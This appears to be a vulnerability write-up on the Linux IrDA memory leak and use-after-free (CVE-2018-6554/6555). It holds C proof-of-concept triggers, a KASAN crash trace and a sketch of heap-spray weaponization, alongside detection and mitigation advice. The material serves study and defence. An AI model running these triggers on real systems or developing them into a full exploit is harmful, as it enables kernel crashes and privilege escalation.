# IRDA use-after-free (CVE-2018-6554)

> An `ias_object` re-inserted into the IrDA IAS hashbin via `irda_setsockopt(IRLMP_IAS_SET)` becomes a dangling queue entry, yielding a use-after-free (CVE-2018-6555) paired with a `bind()` reference leak (CVE-2018-6554).

## Mechanism

!!! note "Why it works"
    IrDA exposes an *Information Access Service* (IAS) database — a `hashbin_t` of
    `struct ias_object` entries, each carrying `irda_queue_t q` links (`q_next` /
    `q_prev`). An `AF_IRDA` socket owns at most one such object through
    `self->ias_obj`.

    Two invariants are broken:

    - **`irda_bind()` leak (CVE-2018-6554):** binding the socket allocates a fresh
      `ias_object` and overwrites `self->ias_obj` without freeing/dequeuing the
      previous one. Re-binding therefore *leaks* the first object's reference while
      it stays linked in the global `irias_objects` hashbin — unbounded memory
      consumption, and a reference the socket no longer tracks.

    - **`irda_setsockopt(IRLMP_IAS_SET)` UAF (CVE-2018-6555):** the option handler
      inserts an object into `irias_objects` via `irias_insert_object()` with no
      check that the object is already queued. Re-inserting the *same* object
      corrupts the hashbin and, after the socket is closed and the object freed,
      leaves a freed `ias_object` still linked in the queue. Subsequent hashbin
      traversal/insertion dereferences and writes through the stale `q_next` /
      `q_prev` pointers — a classic UAF on a SLAB-controllable object.

    Because `ias_object` is a fixed-size kmalloc allocation, an attacker can spray
    the freed slot with controlled data, turning the dangling `q_next`/`q_prev`
    into a write primitive when the kernel performs a queue insertion
    (`mov QWORD PTR [rdx], rbx`-style store on the unlink/enqueue path).

## Walkthrough

The IrDA stack is gated by `CONFIG_IRDA` (mainline `net/irda/`, later moved to
`drivers/staging/irda/net/af_irda.c`). It was removed in v4.17 but persisted in
many distro/LTS kernels (4.4 / 4.9 / 4.14).

Trigger the leak (CVE-2018-6554) — repeatedly bind the same socket:

```c
#include <sys/socket.h>
#include <linux/irda.h>          /* AF_IRDA, struct sockaddr_irda */

int s = socket(AF_IRDA, SOCK_STREAM, 0);

struct sockaddr_irda addr = {0};
addr.sir_family = AF_IRDA;
strncpy(addr.sir_name, "LEAK", sizeof(addr.sir_name));

for (int i = 0; i < 100000; i++)
    bind(s, (struct sockaddr *)&addr, sizeof(addr));
/* each bind() allocates a new ias_object, orphaning the previous one
   inside the global irias_objects hashbin -> kernel memory grows */
```

Trigger the UAF (CVE-2018-6555) — re-insert the bound object via the IAS_SET
option, then free it:

```c
#include <linux/irda.h>

struct irda_ias_set ias = {0};
ias.irda_class_name[0] = '\0';      /* empty class -> reuse self->ias_obj  */
ias.irda_attrib_name[0] = 'A';
ias.irda_attrib_type   = IAS_INTEGER;
ias.attribute.irda_attrib_int = 0x41414141;

/* re-insert the same ias_object into irias_objects (no "already queued" check) */
setsockopt(s, SOL_IRLMP, IRLMP_IAS_SET, &ias, sizeof(ias));

close(s);   /* frees ias_object while it is still linked -> dangling queue node */
```

??? example "Expected crash signature (KASAN, pre-spray)"
    ```text
    BUG: KASAN: use-after-free in hashbin_insert+0x.../0x...
    Write of size 8 at addr ffff8880........ by task poc/....
     hashbin_insert
     irias_insert_object
     irda_setsockopt
     __sys_setsockopt
    Freed by task poc:
     kfree
     __irias_delete_object
     irda_destroy_socket
     irda_release
    ```
    The freed `ias_object` is reached through a stale `q_next`/`q_prev`, confirming
    the dangling hashbin node.

To weaponize, the freed slot is reclaimed with a controlled object of the same
kmalloc size (e.g. `msg_msg`, `setxattr`, or another spray) so that the next
hashbin enqueue writes attacker-chosen pointers — see the cross-linked spray
techniques.

!!! warning
    This is an authorized-research / CTF technique. The reliable path to RIP
    control depends on heap state; naive PoCs typically only crash. Treat the
    write primitive as the goal, not the immediate result.

## Detection

- IrDA is obsolete; on production systems the attack surface should not exist.
  Alert on any process opening `AF_IRDA` (family 23) sockets — there is no
  legitimate modern user.
- Module-load auditing: `irda`/`af_irda` being loaded (autoload via
  `request_module("net-pf-23")`) on a non-IrDA host is suspicious.
- KASAN/SLUB_DEBUG/`slub_debug=FZP` in fuzzing/test fleets catches the UAF and the
  growing `ias_object` leak.

## Mitigation

- **Remove the attack surface:** blacklist the `irda` module and/or set
  `CONFIG_IRDA=n`. Upstream deleted IrDA entirely in v4.17.
- Apply the stable backports (Ubuntu/Debian/Mageia issued fixes for 4.4/4.9/4.14
  trees) which add the missing "already queued" validation and fix the bind leak.
- Restrict obscure address families with seccomp / `setsockcreatecon` so untrusted
  processes cannot reach `socket(AF_IRDA, ...)`.

## References

- [SSD Advisory – IRDA Linux Driver UAF (SSD Secure Disclosure)](https://ssd-disclosure.com/ssd-advisory-irda-linux-driver-uaf/)
- [oss-sec: CVE-2018-6554 and CVE-2018-6555 — irda memory leak and use after free](https://seclists.org/oss-sec/2018/q3/212)
